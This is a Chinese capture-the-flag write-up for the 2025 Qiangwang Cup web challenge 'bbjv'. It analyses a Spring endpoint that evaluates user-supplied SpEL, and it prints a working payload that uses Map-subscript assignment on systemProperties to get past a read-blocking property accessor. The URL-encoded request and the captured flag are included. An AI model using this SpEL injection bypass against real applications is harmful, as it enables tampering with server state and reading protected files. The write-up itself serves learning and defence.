---
赛事: 强网杯（第九届）
年份: 2025
阶段: 初赛
题目: bbjv
方向: Web
来源: https://sakuraraindrop.github.io/2025/11/04/强网杯S9-web, https://cn-sec.com/archives/4597026.html, https://cn-sec.com/archives/4597169.html
抓取时间: 2026-12-13
完整度: 完整
---

# bbjv / Web

## 题面
> a baby spring

## 分析

### 1. 入口
```java
@GetMapping("/check")
public String checkRule(@RequestParam String rule) {
    evaluationService.evaluate(rule);
    File f = new File(System.getProperty("user.home"), "flag.txt");
    if (f.exists()) return read(f);
    ...
}
```
把用户输入 `rule` 交给 `evaluationService.evaluate()` 执行，然后读 `System.getProperty("user.home")/flag.txt`。

Dockerfile 里 flag 在 `/tmp/flag.txt` —— 说明正常路径读不到（home 不是 /tmp），**必须把 `user.home` 改成 `/tmp`**。

### 2. 用的是 SpEL
```java
SpelExpressionParser parser = new SpelExpressionParser();
Expression exp = parser.parseExpression(expression, new TemplateParserContext());
```
`TemplateParserContext` 的前后缀是 `#{` / `}`，所以输入要写成 `#{...}`。

### 3. 防护：SimpleEvaluationContext + 只读 PropertyAccessor
```java
@Bean
public SpelConfig spelConfig() {
    SimpleEvaluationContext ctx = SimpleEvaluationContext
        .forPropertyAccessors(new SecurePropertyAccessor())
        .build();
    ctx.setVariable("systemProperties", System.getProperties());
    return ...;
}

public class SecurePropertyAccessor extends ReflectivePropertyAccessor {
    @Override
    public boolean canRead(EvaluationContext context, Object target, String name) {
        return false;                      // 禁止所有属性读
    }
}
```

`canRead` 恒 false 挡住了 `#systemProperties.user.home` 这种属性访问。

### 4. 绕过：Map 下标读写不过 `canRead`
`SimpleEvaluationContext` 仍然允许对 `Map` 做 `[]` 下标读写（走 `MapAccessor`，不走 `ReflectivePropertyAccessor`）。而 `System.getProperties()` 返回的正是 `Properties`（extends `Hashtable` = `Map`）。于是：

```
#{#systemProperties['user.home']='/tmp'}
```

即可把 `user.home` 改成 `/tmp`。

### 5. 发包
URL 编码后：
```
/check?rule=%23%7B%23systemProperties%5B%27user.home%27%5D%3D%27%2Ftmp%27%7D
```
（SAINTSEC 的版本没对 `'` 编码：`/check?rule=%23%7B%23systemProperties%5B'user.home'%5D%3D'%2Ftmp'%7D` 也能用。）

本次请求执行完 setter 后，`f.exists()` 变真 → 直接回显 `/tmp/flag.txt`。

### 6. 为什么一次请求就够
`System.getProperties()` 是**全局单例**，`Properties.setProperty` 改的是 JVM 级状态。所以同一个请求里改完立刻读就能拿到 —— 不需要两个请求。

## 脚本
`exp.sh`（curl 一行）。

## flag
```
flag{e5c09a17-be4a-4b68-a411-f93bb874b233}
```

## 备注
- 出题点很典型：「`canRead` 拦住了所有属性访问，但忘了 Map 下标」。`SimpleEvaluationContext` 的设计目标就是「不支持方法调用/属性写」，但它**默认允许 Map 下标写**，这是 SpEL 常见绕过。
- 附件 `bbjv_....zip`（20.3 MB）里有 `app.jar` 与 `flag.txt`（14 字节，与真 flag 长度不符，是占位）。
